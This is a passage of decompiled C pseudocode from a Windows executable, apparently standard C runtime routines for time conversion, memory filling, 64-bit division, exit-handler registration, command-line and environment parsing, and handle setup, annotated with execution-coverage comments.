  int v19;
  int v20;
  unsigned __int16 v21;
  unsigned __int16 v22;
  unsigned __int16 v23;
  int v24;
  int v25;
  int v26;
  unsigned __int8 v27;
  int v28;
  int var_8;

  var_8 = 0;
  v1 = sub_4067ab(&var_8);
  if (v1 != 0) {
    // never ran
    sub_4031f6();
  }
  if (var_8 == 0) {
    return v1;
  }
  v2 = *(int *)(a1 + 20);
  if (v2 != dword_412460 || v2 != dword_41246c) {
    if (dword_519ecc == 0) {
      // never ran
      if (v2 > 106) {
        v3 = 2;
        v4 = 3;
        v5 = 11;
        v6 = 1;
      }
      else {
        v3 = 1;
        v4 = 4;
        v5 = 10;
        v6 = 5;
      }
      sub_406114(v4, 2, 1, 1, v2, v3, 0, 0, 0, 0, 0);
      sub_406114(v5, 2, 0, 1,*(int *)(a1 + 20), v6, 0, 0, 0, 0, 0);
    }
    else {
      v7 = word_519ec6;
      v8 = word_519ec0;
      v9 = word_519ec4;
      v10 = word_519ec2;
      if (word_519eb8 != 0) {
        // never ran
        v11 = 0;
        v12 = 0;
        v13 = 0;
        v14 = word_519ebe;
      }
      else {
        v11 = 1;
        v12 = word_519ebe;
        v13 = word_519ebc;
        v14 = 0;
      }
      sub_406114((unsigned int)word_519eba,(unsigned int)v8, 1, v11, v2,(unsigned int)v12,(unsigned int)v13,(unsigned int)v14,(unsigned int)v10,(unsigned int)v9,(unsigned int)v7);
      v15 = word_519e72;
      v16 = word_519e6c;
      v17 = word_519e70;
      v18 = word_519e6e;
      if (word_519e64 != 0) {
        // never ran
        v19 = 0;
        v20 = *(int *)(a1 + 20);
        v21 = 0;
        v22 = 0;
        v23 = word_519e6a;
      }
      else {
        v19 = 1;
        v20 = *(int *)(a1 + 20);
        v21 = word_519e6a;
        v22 = word_519e68;
        v23 = 0;
      }
      sub_406114((unsigned int)word_519e66,(unsigned int)v16, 0, v19, v20,(unsigned int)v21,(unsigned int)v22,(unsigned int)v23,(unsigned int)v18,(unsigned int)v17,(unsigned int)v15);
    }
  }
  v24 = dword_412464;
  v25 = dword_412470;
  v26 = *(int *)(a1 + 28);
  if (v25 <= v24) {
    // never ran
    if (v26 < v25 || v24 < v26) {
      v27 = 1;
      return v27;
    }
    if (v26 <= v25 || v24 <= v26) {
      goto LABEL_4064a3;
    }
  }
  else if (v26 >= v24 && v25 >= v26) {
    // never ran
    if (v26 <= v24 || v25 <= v26) {
      goto LABEL_4064a3;
    }
    v27 = 1;
    return v27;
  }
  v27 = 0;
  return v27;
LABEL_4064a3:
  v28 = ((*(int *)(a1 + 8) * 60 + *(int *)(a1 + 4)) * 60 + *(int *)a1) * 1000;
  if (v26 != v24) {
    // never ran
    v27 = v28 < dword_412474;
  }
  else {
    // never ran
    v27 = dword_412468 <= v28;
  }
  return v27;
}


int __cdecl sub_4064e2(void)
{
  int var_14 [2];

  // right only while nothing it calls raises an exception: what it does then is not written
  var_14[1] = (int)sub_404900;
  var_14[0] = __readfsdword(0);
  if (dword_519ed4 != 0) {
    return (int)var_14;
  }
  sub_407db7(6);
  if (dword_519ed4 == 0) {
    sub_405e01();
    dword_519ed4++;
  }
  return sub_406528();
}


int __cdecl sub_406528(void)
{

  return sub_407cde(6);
}


int __cdecl sub_406531(int a1)
{
  int v1;

  // right only while nothing it calls raises an exception: what it does then is not written
  sub_407db7(6);
  v1 = sub_40630b(a1);
  sub_406569();
  return v1;
}


int __cdecl sub_406569(void)
{

  return sub_407cde(6);
}


int __cdecl sub_406572(int a1, int a2)
{
  unsigned int v1;
  int v2;
  __int64 v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  __int64 v9;
  int v10;
  __int64 v11;
  unsigned int v12;
  int v13;
  unsigned int v14;
  int v15;
  unsigned __int8 v16;
  int v17;
  int v18;
  unsigned __int8 v19;
  __int64 v20;
  __int64 v21;
  unsigned int v22;
  int v23;
  int v24;
  int v25;
  int v26;
  __int64 v27;
  __int64 v28;
  int v29;
  __int64 v30;
  unsigned int v31;
  int v32;
  __int64 v33;
  int v34;
  int v35;
  int v36;

  if (a1 != 0) {
    sub_406850(a1, 255, 36);
    if (a2 != 0) {
      v1 = *(_DWORD *)a2;
      v2 = *(int *)(a2 + 4);
      if ((v2 > -1 || v2 > -2 && v1 > 0xffff573fU) && (v2 < 7 || v2 < 8 && v1 < 0x934126d0U)) {
        v3 = sub_4068d0(v1, v2, 31536000, 0);
        v4 = (int)v3 + 70;
        v5 = (int)v3 + 69;
        v6 = ((int)v3 + 369) / 400 - v5 / 100;
        v7 = (int)v3 + (v5 >> 31 & 3);
        v8 = v6 + (v7 + 69 >> 2) - 17;
        v9 = sub_40b640((int)v3,(int)v3 >> 31,-365,-1);
        v10 = (int)((unsigned __int64)v9 >> 32) - (v8 >> 31) - ((unsigned int)v9 < (unsigned int)v8);
        v11 = sub_40b640((int)v9 - v8, v10, 86400, 0);
        v12 = v1 + (unsigned int)v11;
        v13 = v2 + (int)((unsigned __int64)v11 >> 32) + (v12 < (unsigned int)v11);
        if (v13 <= 0 && v13 < 0) {
          v14 = v12 + 31536000;
          v13 += v14 < 31536000;
          v15 = (int)(v5 & 0x80000003U);
          if (v15 > -1) {
            v16 = v15 == 0;
          }
          else {
            // never ran
            v16 = (v15 - 1 | 0xfffffffcU) == -1;
          }
          if (v16 != 0) {
            // never ran
            if (v5 % 100 != 0) {
              goto LABEL_4066ab;
            }
          }
          if (((int)v3 + 1969) % 400 != 0) {
            v17 = 0;
            goto LABEL_4066ec;
          }
LABEL_4066ab:
          v12 += 31622400;
          v13 += v12 < 86400;
        }
        else {
          v18 = (int)(v4 & 0x80000003U);
          if (v18 > -1) {
            // never ran
            v19 = v18 == 0;
          }
          else {
            // never ran
            v19 = (v18 - 1 | 0xfffffffcU) == -1;
          }
          if ((v19 == 0 || v4 % 100 == 0) && ((int)v3 + 1970) % 400 != 0) {
            v5 = v4;
            v14 = v12;
            v17 = 0;
            goto LABEL_4066ec;
          }
          v5 = v4;
        }
        v14 = v12;
        v17 = 1;
LABEL_4066ec:
        *(int *)(a1 + 20) = v5;
        v20 = sub_4068d0(v14, v13, 86400, 0);
        *(int *)(a1 + 28) = (int)v20;
        v21 = sub_40b640((int)v20,(int)v20 >> 31,-86400,-1);
        v22 = v14 + (unsigned int)v21;
        v23 = v13 + (int)((unsigned __int64)v21 >> 32) + (v22 < (unsigned int)v21);
        if (v17 != 0) {
          v24 = (int)&dword_412e50;
        }
        else {
          v24 = (int)&dword_412e84;
        }
        v25 = *(int *)(a1 + 28);
        if (v25 <= *(int *)(v24 + 4)) {
          v26 = 1;
        }
        else {
          for (v26 = 1; *(int *)(v24 + v26 * 4) < v25; v26++) {
          }
        }
        *(int *)(a1 + 16) = v26 - 1;
        *(int *)(a1 + 12) = v25 - *(int *)(v24 + v26 * 4 - 4);
        v27 = sub_4068d0(*(int *)a2,*(int *)(a2 + 4), 86400, 0);
        *(int *)(a1 + 24) = ((int)v27 + 4) % 7;
        v28 = sub_4068d0(v22, v23, 3600, 0);
        *(int *)(a1 + 8) = (int)v28;
        v29 = (int)v28 >> 31;
        v30 = sub_40b640((int)v28, v29,-3600,-1);
        v31 = v22 + (unsigned int)v30;
        v32 = v23 + (int)((unsigned __int64)v30 >> 32) + (v31 < (unsigned int)v30);
        v33 = sub_4068d0(v31, v32, 60, 0);
        *(int *)(a1 + 4) = (int)v33;
        v34 = (int)v31 - (int)v33 * 60;
        *(int *)a1 = v34;
        *(int *)(a1 + 32) = 0;
        return 0;
      }
      v35 = sub_402f63();
      *(int *)v35 = 22;
      return 22;
    }
  }
  v36 = sub_402f63();
  *(int *)v36 = 22;
  sub_403248();
  return 22;
}


int __cdecl sub_4067ab(int a1)
{
  int v1;

  if (a1 != 0) {
    *(int *)a1 = dword_41247c[0];
    return 0;
  }
  v1 = sub_402f63();
  *(int *)v1 = 22;
  sub_403248();
  return 22;
}


int __cdecl sub_4067d8(int a1)
{
  int v1;

  if (a1 != 0) {
    *(int *)a1 = dword_412480[0];
    return 0;
  }
  v1 = sub_402f63();
  *(int *)v1 = 22;
  sub_403248();
  return 22;
}


int __cdecl sub_406805(int a1)
{
  int v1;

  if (a1 != 0) {
    *(int *)a1 = dword_412478[0];
    return 0;
  }
  v1 = sub_402f63();
  *(int *)v1 = 22;
  sub_403248();
  return 22;
}


int __cdecl sub_406832(void)
{

  return (int)&dword_41247c;
}


int __cdecl sub_406838(void)
{

  return (int)&dword_412480;
}


int __cdecl sub_40683e(void)
{

  return (int)&dword_412478;
}


int __cdecl sub_406844(void)
{

  return (int)&off_412508;
}


__int64 __cdecl sub_406850(unsigned int a1, unsigned __int8 a2, unsigned int a3)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  int v4;
  int v5;
  int v6;
  unsigned int v7;
  unsigned int v8;
  unsigned int v9;
  int v10;
  unsigned int v11;
  unsigned int v12;
  int v13;
  unsigned int v14;
  unsigned int v15;
  unsigned int v16;
  int v17;
  int v18;
  unsigned int count;
  unsigned int index;
  int v21;
  unsigned int v22;
  int v23;
  int v24;
  unsigned int count2;
  unsigned int index2;

  if (a3 == 0) {
    // never ran
    return CONCAT44(a3, a1);
  }
  if (a2 != 0 || (a3 < 128 || dword_51a1ec == 0)) {
    if (a3 < 4) {
      v1 = a1;
    }
    else {
      v2 = -a1 & 3;
      if (v2 == 0) {
        v1 = a1;
      }
      else {
        // never ran
        v3 = 0;
        while (true) {
          if (v3 >= v2) {
            a3 -= v2;
            v1 = a1 + v3;
            break;
          }
          *(_BYTE *)(a1 + v3) = a2;
          v3++;
        }
      }
      v4 = (int)a3 & 3;
      v5 = (int)(a3 >> 2);
      if (v5 != 0) {
        __stosd(v1,(unsigned int)a2 * 0x1010101, v5);
        if (v4 == 0) {
          return CONCAT44((unsigned int)v4, a1);
        }
        v1 += v5 * 4;
      }
      a3 = v4;
    }
    do {
      *(_BYTE *)v1 = a2;
      a3--;
      v1++;
    } while (a3 != 0);
    return CONCAT44(a3, a1);
  }
  v6 = (int)a1 & 0xf;
  if (v6 != 0) {
    // never ran
    v7 = -(unsigned int)v6 + 16;
    v8 = v7 & 3;
    v9 = 0;
    while (true) {
      v10 = (int)a1 + (int)v9;
      if (v9 >= v8) {
        break;
      }
      *(_BYTE *)(a1 + v9) = 0;
      v9++;
    }
    v11 = v7 >> 2;
    v12 = 0;
    while (true) {
      if (v12 >= v11) {
        a3 -= v7;
        v13 = v10 + v12 * 4;
        break;
      }
      *(int *)(v10 + v12 * 4) = 0;
      v12++;
    }
  }
  else {
    v13 = a1;
  }
  v14 = a3 & 0x7f;
  v15 = a3 >> 7;
  v16 = 0;
  while (true) {
    // never ran
    v17 = v13 + (int)v16 * 128;
    if (v16 >= v15) {
      break;
    }
    v18 = v13 + (int)v16 * 128;
    *(__int64 *)v18 = 0;
    *(__int64 *)(v18 + 8) = 0;
    *(__int64 *)(v18 + 16) = 0;
    *(__int64 *)(v18 + 24) = 0;
    *(__int64 *)(v18 + 32) = 0;
    *(__int64 *)(v18 + 40) = 0;
    *(__int64 *)(v18 + 48) = 0;
    *(__int64 *)(v18 + 56) = 0;
    *(__int64 *)(v18 + 64) = 0;
    *(__int64 *)(v18 + 72) = 0;
    *(__int64 *)(v18 + 80) = 0;
    *(__int64 *)(v18 + 88) = 0;
    *(__int64 *)(v18 + 96) = 0;
    *(__int64 *)(v18 + 104) = 0;
    *(__int64 *)(v18 + 112) = 0;
    *(__int64 *)(v18 + 120) = 0;
    v16++;
  }
  if (v14 == 0) {
    // never ran
    return CONCAT44(v14, a1);
  }
  count = v14 >> 4;
  for (index = 0; index < count; index++) {
    // never ran
    v21 = v17 + (int)index * 16;
    *(__int64 *)v21 = 0;
    *(__int64 *)(v21 + 8) = 0;
  }
  v22 = a3 & 0xf;
  if (v22 == 0) {
    // never ran
    return CONCAT44(v22, a1);
  }
  v23 = v17 + index * 16;
  for (v24 = v22 >> 2; v24 != 0; v24--) {
    // never ran
    *(int *)v23 = 0;
    v23 += 4;
  }
  count2 = a3 & 3;
  for (index2 = 0; index2 < count2; index2++) {
    // never ran
    *(_BYTE *)(v23 + index2) = 0;
  }
  return CONCAT44((unsigned int)v24, a1);
}


__int64 __stdcall sub_4068d0(unsigned int a1, unsigned int a2, unsigned int a3, int a4)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  unsigned int v5;
  int v6;
  unsigned int v7;
  unsigned int v8;
  int v9;
  unsigned int v10;
  int v11;

  if ((int)a2 > -1) {
    v1 = 0;
  }
  else {
    // never ran
    v1 = 1;
    a2 = -a2 - (unsigned int)(a1 != 0);
    a1 = -a1;
  }
  if (a4 <= -1) {
    // never ran
    a4 = -a4 - (unsigned int)(a3 != 0);
    a3 = -a3;
    v1++;
  }
  if (a4 != 0) {
    v2 = a4;
    v3 = a3;
    v4 = a2;
    v5 = a1;
    while (true) {
      // never ran
      v6 = (int)(v2 >> 1);
      if (v6 == 0) {
        break;
      }
      v3 = v3 >> 1 | v2 << 31;
      v2 = v6;
      v5 = v5 >> 1 | v4 << 31;
      v4 >>= 1;
    }
    v7 = (unsigned int)(((unsigned __int64)(v5 >> 1) | (unsigned __int64)v4 << 31) / (unsigned __int64)(v3 >> 1 | v2 << 31));
    v8 = v7 * (unsigned int)a4;
    v9 = (int)((unsigned __int64)a3 * (unsigned __int64)v7 >> 32);
    v10 = (unsigned int)v9 + v8;
    if (v10 < v8 || (a2 < v10 || a2 <= v10 && a1 < a3 * v7)) {
      // never ran
      v7--;
    }
    v11 = 0;
  }
  else {
    v11 = a2 / a3;
    v7 = (int)(CONCAT44(a2 % a3, a1) / (unsigned __int64)a3);
  }
  if (v1 != 1) {
    return CONCAT44((unsigned int)v11, v7);
  }
  return CONCAT44(-(unsigned int)v11 - (unsigned int)(v7 != 0),-v7);
}


int __cdecl sub_406a32(void)
{
  int v1;
  int v2;
  int v3;

  v1 = sub_40785d();
  if (v1 != 0) {
    if (*(int *)(v1 + 68) == 0) {
      v2 = sub_408789(36);
      *(int *)(v1 + 68) = v2;
      if (v2 == 0) {
        v3 = sub_402f63();
        *(int *)v3 = 12;
        return 0;
      }
    }
    return *(int *)(v1 + 68);
  }
  v3 = sub_402f63();
  *(int *)v3 = 12;
  return 0;
}


__int64 __stdcall sub_406c00(unsigned int a1, unsigned int a2, unsigned int a3, int a4)
{
  unsigned int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  unsigned int v6;
  unsigned int v7;
  __int64 v8;
  unsigned int v9;

  if (a4 == 0) {
    return CONCAT44(a2 / a3,(unsigned int)(CONCAT44(a2 % a3, a1) / (unsigned __int64)a3));
  }
  v1 = a4;
  v2 = a3;
  v3 = a2;
  v4 = a1;
  while (true) {
    // never ran
    v5 = (int)(v1 >> 1);
    if (v5 == 0) {
      break;
    }
    v2 = v2 >> 1 | v1 << 31;
    v1 = v5;
    v4 = v4 >> 1 | v3 << 31;
    v3 >>= 1;
  }
  v6 = (unsigned int)(((unsigned __int64)(v4 >> 1) | (unsigned __int64)v3 << 31) / (unsigned __int64)(v2 >> 1 | v1 << 31));
  v7 = v6 * (unsigned int)a4;
  v8 = (__int64)a3 * (__int64)v6;
  v9 = (unsigned int)((unsigned __int64)v8 >> 32) + v7;
  if (v9 < v7 || (a2 < v9 || a2 <= v9 && a1 < a3 * v6)) {
    // never ran
    v6--;
  }
  return v6;
}


int __cdecl sub_406dad(int a1)
{
  unsigned int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  unsigned int v6;
  int v7;
  unsigned int v8;
  int v9;
  int v10;
  int v11;

  v1 = DecodePointer(dword_51b32c);
  v2 = DecodePointer(dword_51b328);
  if (v2 >= v1) {
    v3 = v2 - v1;
    if (v3 <= 0xfffffffbU) {
      v4 = sub_40b79e(v1);
      if (v3 + 4 > v4) {
        if (v4 > 2047) {
          // never ran
          v5 = 2048;
        }
        else {
          v5 = v4;
        }
        v6 = (unsigned int)v5 + v4;
        if (v6 >= v4) {
          // never ran
          v7 = sub_40881a(v1, v6);
          if (v7 != 0) {
            goto LABEL_406e2d;
          }
        }
        v8 = v4 + 16;
        if (v8 < v4) {
          return 0;
        }
        v7 = sub_40881a(v1, v8);
        if (v7 == 0) {
          return 0;
        }
LABEL_406e2d:
        v9 = EncodePointer(v7);
        dword_51b32c = v9;
        v2 = v7 + ((int)v3 >> 2) * 4;
      }
      v10 = EncodePointer(a1);
      *(int *)v2 = v10;
      v11 = EncodePointer(v2 + 4);
      dword_51b328 = v11;
      return a1;
    }
  }
  return 0;
}


int __cdecl sub_406e94(int a1)
{
  int v1;

  // right only while nothing it calls raises an exception: what it does then is not written
  sub_402a4d();
  v1 = sub_406dad(a1);
  sub_406eca();
  return v1;
}


int __cdecl sub_406eca(void)
{

  return sub_402a56();
}


int __cdecl sub_406ed0(int a1)
{

  return (unsigned int)(sub_406e94(a1) != 0) - 1;
}


int __cdecl sub_406f83(int a1, int a2)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;

  v1 = sub_40785d();
  if (v1 == 0) {
    return v1;
  }
  v2 = *(_DWORD *)(v1 + 92);
  v3 = v2;
  while (*(int *)v3 != a1) {
    // never ran
    v3 += 12;
    if (v3 >= v2 + 144) {
      goto LABEL_406fb2;
    }
  }
LABEL_406fb2:
  if (v2 + 144 <= v3 || *(int *)v3 != a1) {
    // never ran
    v3 = 0;
  }
  if (v3 != 0) {
    v4 = *(int *)(v3 + 8);
    if (v4 != 0) {
      // never ran
      if (v4 != 5) {
        if (v4 != 1) {
          v5 = *(int *)(v1 + 96);
          *(int *)(v1 + 96) = a2;
          v6 = *(int *)(v3 + 4);
          if (v6 != 8) {
            *(int *)(v3 + 8) = 0;
            (*(code *)v4)(v6);
          }
          else {
            for (v7 = 36; v7 < 144; v7 += 12) {
              *(int *)(v7 + *(int *)(v1 + 92) + 8) = 0;
            }
            v8 = *(int *)v3;
            v9 = *(int *)(v1 + 100);
            if (v8 != -0x3fffff72) {
              if (v8 != -0x3fffff70) {
                if (v8 != -0x3fffff6f) {
                  if (v8 != -0x3fffff6d) {
                    if (v8 != -0x3fffff73) {
                      if (v8 != -0x3fffff71) {
                        if (v8 != -0x3fffff6e) {
                          if (v8 != -0x3ffffd4b) {
                            if (v8 == -0x3ffffd4c) {
                              *(int *)(v1 + 100) = 142;
                            }
                          }
                          else {
                            *(int *)(v1 + 100) = 141;
                          }
                        }
                        else {
                          *(int *)(v1 + 100) = 138;
                        }
                      }
                      else {
                        *(int *)(v1 + 100) = 134;
                      }
                    }
                    else {
                      *(int *)(v1 + 100) = 130;
                    }
                  }
                  else {
                    *(int *)(v1 + 100) = 133;
                  }
                }
                else {
                  *(int *)(v1 + 100) = 132;
                }
              }
              else {
                *(int *)(v1 + 100) = 129;
              }
            }
            else {
              *(int *)(v1 + 100) = 131;
            }
            (*(code *)v4)(8);
            *(int *)(v1 + 100) = v9;
          }
          *(int *)(v1 + 96) = v5;
        }
        v10 = -1;
        return v10;
      }
      *(int *)(v3 + 8) = 0;
      v10 = 1;
      return v10;
    }
  }
  v10 = 0;
  return v10;
}


int __cdecl sub_4070cd(void)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;

  if (dword_51b330 == 0) {
    // never ran
    sub_409907();
  }
  v1 = dword_519474;
  if (v1 != 0) {
    v2 = 0;
    while (*(_BYTE *)v1 != 0) {
      if (*(_BYTE *)v1 != '=') {
        v2++;
      }
      v3 = sub_4081d0(v1);
      v1 += v3 + 1;
    }
    v4 = sub_4087ce(v2 + 1, 4);
    dword_5197b4 = v4;
    if (v4 != 0) {
      for (v5 = dword_519474; *(_BYTE *)v5 != 0; v5 += v6 + 1) {
        v6 = sub_4081d0(v5);
        v7 = v6 + 1;
        if (*(_BYTE *)v5 != '=') {
          v8 = sub_4087ce(v7, 1);
          *(int *)v4 = v8;
          if (v8 == 0) {
            // never ran
            sub_403258(dword_5197b4);
            dword_5197b4 = 0;
            v9 = -1;
            return v9;
          }
          v10 = sub_408f21(v8, v7, v5);
          if (v10 != 0) {
            // never ran
            sub_4031f6();
          }
          v4 += 4;
        }
      }
      sub_403258(dword_519474);
      dword_519474 = 0;
      *(int *)v4 = 0;
      dword_51b324 = 1;
      v9 = 0;
      return v9;
    }
  }
  return -1;
}


int __cdecl sub_4071a9(int a1, int a2, int a3, int a4, int a5)
{
  unsigned __int8 v1;
  unsigned __int8 v2;
  int v3;
  int v4;
  unsigned __int8 v5;
  unsigned int v6;
  unsigned __int8 v7;
  int v8;
  unsigned int v9;
  char v10;
  int v11;
  int v12;

  *(int *)a2 = 0;
  *(int *)a5 = 1;
  if (a3 != 0) {
    *(int *)a3 = a4;
    a3 += 4;
  }
  v1 = 0;
  while (true) {
    if (*(_BYTE *)a1 != '"') {
      (*(int *)a2)++;
      if (a4 != 0) {
        *(_BYTE *)a4 = *(_BYTE *)a1;
        a4++;
      }
      v2 = *(_BYTE *)a1;
      v3 = a1 + 1;
      v4 = sub_40b824((unsigned int)v2);
      if (v4 != 0) {
        // never ran
        (*(int *)a2)++;
        if (a4 != 0) {
          *(_BYTE *)a4 = *(_BYTE *)v3;
          a4++;
        }
        v3 = a1 + 2;
      }
      if (v2 == 0) {
        a1 = v3 - 1;
        goto LABEL_40723d;
      }
      a1 = v3;
    }
    else {
      a1++;
      v1 = v1 == 0;
      v2 = 34;
    }
    if (v1 == 0) {
      v1 = 0;
      if (v2 == ' ' || v2 == 9) {
        break;
      }
    }
  }
  if (a4 != 0) {
    // never ran
    *(_BYTE *)(a4 - 1) = 0;
  }
LABEL_40723d:
  v5 = 0;
  while (*(_BYTE *)a1 != 0) {
    // never ran
    while (*(_BYTE *)a1 == ' ' || *(_BYTE *)a1 == 9) {
      a1++;
    }
    if (*(_BYTE *)a1 == 0) {
      break;
    }
    if (a3 != 0) {
      *(int *)a3 = a4;
      a3 += 4;
    }
    (*(int *)a5)++;
    while (true) {
      for (v6 = 0; *(_BYTE *)(a1 + v6) == '\\'; v6++) {
      }
      a1 += (int)v6;
      if (*(_BYTE *)a1 != '"') {
        v7 = 1;
      }
      else {
        if ((v6 & 1) != 0) {
          v7 = 1;
        }
        else {
          if (v5 != 0) {
            v8 = a1 + 1;
            if (*(_BYTE *)v8 == '"') {
              a1 = v8;
              v7 = 1;
              goto LABEL_4072ab;
            }
          }
          v5 = v5 == 0;
          v7 = 0;
        }
LABEL_4072ab:
        v6 >>= 1;
      }
      if (v6 != 0) {
        for (v9 = 0; v9 < v6; v9++) {
          if (a4 != 0) {
            *(_BYTE *)a4 = '\\';
            a4++;
          }
          (*(int *)a2)++;
        }
      }
      v10 = *(char *)a1;
      if (v10 == 0 || v5 == 0 && (v10 == ' ' || v10 == 9)) {
        break;
      }
      if (v7 != 0) {
        if (a4 == 0) {
          v11 = sub_40b824((int)v10);
          if (v11 != 0) {
            (*(int *)a2)++;
            a1++;
          }
        }
        else {
          v12 = sub_40b824((int)v10);
          if (v12 != 0) {
            *(_BYTE *)a4 = *(_BYTE *)a1;
            (*(int *)a2)++;
            a4++;
            a1++;
          }
          *(_BYTE *)a4 = *(_BYTE *)a1;
          a4++;
        }
        (*(int *)a2)++;
      }
      a1++;
    }
    if (a4 != 0) {
      *(_BYTE *)a4 = 0;
      a4++;
    }
    (*(int *)a2)++;
  }
  if (a3 != 0) {
    *(int *)a3 = 0;
  }
  (*(int *)a5)++;
  return a3;
}


int __cdecl sub_407343(void)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  int v4;
  unsigned int v5;
  int v6;
  int var_10;
  int var_C_2 [2];

  if (dword_51b330 == 0) {
    sub_409907();
  }
  byte_519fdc = 0;
  GetModuleFileNameA(0,&byte_519ed8, 260);
  v1 = dword_51b33c;
  dword_5197c4 = (int)&byte_519ed8;
  if (v1 != 0) {
    var_C_2[1] = v1;
    if (*(_BYTE *)v1 != 0) {
      goto LABEL_40738e;
    }
  }
  var_C_2[1] = (int)&byte_519ed8;
LABEL_40738e:
  sub_4071a9(var_C_2[1],&var_10, 0, 0, var_C_2);
  v2 = (unsigned int)var_C_2[0];
  if (v2 <= 0x3ffffffe) {
    v3 = (unsigned int)var_10;
    if (v3 <= 0xfffffffeU) {
      v4 = (int)v2 << 2;
      v5 = (unsigned int)v4 + v3;
      if (v5 >= v3) {
        v6 = sub_408789(v5);
        if (v6 != 0) {
          sub_4071a9(var_C_2[1],&var_10, v6, v4 + v6, var_C_2);
          dword_5197a8 = var_C_2[0] - 1;
          dword_5197ac = v6;
          return 0;
        }
      }
    }
  }
  return -1;
}


int __cdecl sub_4073fe(void)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int length;

  v1 = GetEnvironmentStringsW();
  if (v1 == 0) {
    return 0;
  }
  v2 = v1;
  if (*(_WORD *)v1 != 0) {
    while (true) {
      v3 = v2 + 2;
      if (*(_WORD *)v3 != 0) {
        v2 = v3;
      }
      else {
        v2 += 4;
        if (*(_WORD *)v2 == 0) {
          break;
        }
      }
    }
  }
  v4 = (v2 - v1 >> 1) + 1;
  v5 = WideCharToMultiByte(0, 0, v1, v4, 0, 0, 0, 0);
  if (v5 != 0) {
    v6 = sub_408789(v5);
    if (v6 != 0) {
      length = WideCharToMultiByte(0, 0, v1, v4, v6, v5, 0, 0);
      if (length == 0) {
        // never ran
        sub_403258(v6);
        v6 = 0;
      }
      FreeEnvironmentStringsW(v1);
      return v6;
    }
  }
  FreeEnvironmentStringsW(v1);
  v6 = 0;
  return v6;
}


int __cdecl sub_407495(void)
{
  typedef struct {
    unsigned __int8 unknown_0[50];
    unsigned __int16 f_32;
    int f_34;
    unsigned __int8 unknown_38[12];
    int f_44;
    int f_48;
  } LocalFrame;
  unsigned int v1;
  unsigned int v2;
  int v3;
  int v4;
  int v5;
  unsigned int v6;
  unsigned int v7;
  int index;
  int v9;
  unsigned __int8 v10;
  int file_type;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  int v18;
  int v19;
  int v20;
  int file_type2;
  int v22;
  int v23;
  int v24;
  int v25;
  int v26;
  int v27;
  LocalFrame frame;

  GetStartupInfoW(&frame);
  v1 = sub_4087ce(32, 64);
  if (v1 == 0) {
    return -1;
  }
  *(_DWORD *)&dword_51a200 = v1;
  dword_51a1f4 = 32;
  if (v1 + 2048 > v1) {
    v2 = v1 + 5;
    while (true) {
      *(int *)(v2 - 5) = -1;
      *(_WORD *)(v2 - 1) = 2560;
      *(int *)(v2 + 3) = 0;
      *(_WORD *)(v2 + 31) = 2560;
      *(_BYTE *)(v2 + 33) = 10;
      *(int *)(v2 + 51) = 0;
      *(_BYTE *)(v2 + 47) = 0;
      if (v2 + 59 >= *(_DWORD *)&dword_51a200 + 2048) {
        break;
      }
      v2 += 64;
    }
  }
  if (frame.f_32 != 0) {
    // never ran
    v3 = frame.f_34;
    if (v3 != 0) {
      v4 = *(int *)v3;
      frame.f_48 = v3 + 4;
      frame.f_44 = v3 + v4 + 4;
      if (v4 >= 2048) {
        v4 = 2048;
      }
      v5 = (int)&unk_51a204;
      while (dword_51a1f4 < v4) {
        v6 = sub_4087ce(32, 64);
        if (v6 == 0) {
          v4 = dword_51a1f4;
          goto LABEL_4075b0;
        }
        dword_51a1f4 += 32;
        *(_DWORD *)v5 = v6;
        if (v6 + 2048 > v6) {
          v7 = v6 + 5;
          while (true) {
            *(int *)(v7 - 5) = -1;
            *(int *)(v7 + 3) = 0;
            *(_BYTE *)(v7 + 31) &= 128;
            *(int *)(v7 + 51) = 0;
            *(_WORD *)(v7 - 1) = 2560;
            *(_WORD *)(v7 + 32) = 2570;
            *(_BYTE *)(v7 + 47) = 0;
            if (v7 + 59 >= *(_DWORD *)v5 + 2048) {
              break;
            }
            v7 += 64;
          }
        }
        v5 += 4;
      }
LABEL_4075b0:
      for (index = 0; index < v4; index++) {
        v9 = *(int *)frame.f_44;
        if (v9 != -1 && v9 != -2) {
          v10 = *(_BYTE *)frame.f_48;
          if ((unsigned __int8)(v10 & 1) != 0) {
            if ((unsigned __int8)(v10 & 8) == 0) {
              file_type = GetFileType(v9);
              if (file_type == 0) {
                goto LABEL_40761c;
              }
            }
            v12 = ((index & 0x1f) << 6) + *(int *)((index >> 5) * 4 + (int)&dword_51a200);
            *(int *)v12 = *(int *)frame.f_44;
            *(_BYTE *)(v12 + 4) = *(_BYTE *)frame.f_48;
            v13 = InitializeCriticalSectionAndSpinCount(v12 + 12, 4000);
            if (v13 == 0) {
              v14 = -1;
              return v14;
            }
            v15 = v12 + 8;
            (*(int *)v15)++;
          }
        }
LABEL_40761c:
        frame.f_44 += 4;
        frame.f_48++;
      }
    }
  }
  v16 = 0;
  while (true) {
    if (v16 >= 3) {
      SetHandleCount(dword_51a1f4);
      v14 = 0;
      return v14;
    }
    v17 = (v16 << 6) + *(int *)&dword_51a200;
    v18 = *(int *)v17;
    if (v18 == -1 || v18 == -2) {
      *(_BYTE *)(v17 + 4) = 129;
      if (v16 != 0) {
        v19 = -(unsigned int)(v16 != 1) - 11;
      }
      else {
        v19 = -10;
      }
      v20 = GetStdHandle(v19);
      if (v20 != -1 && v20 != 0) {
        file_type2 = GetFileType(v20);
        if (file_type2 != 0) {
          *(int *)v17 = v20;
          if ((unsigned __int8)file_type2 != 2) {
            if ((unsigned __int8)file_type2 == 3) {
              v22 = v17 + 4;
              *(_BYTE *)v22 |= 8;
            }
          }
          else {
            v23 = v17 + 4;
            *(_BYTE *)v23 |= 64;
          }
          v24 = InitializeCriticalSectionAndSpinCount(v17 + 12, 4000);
          if (v24 == 0) {
            break;
          }
          v25 = v17 + 8;
          (*(int *)v25)++;
          goto LABEL_4076b8;
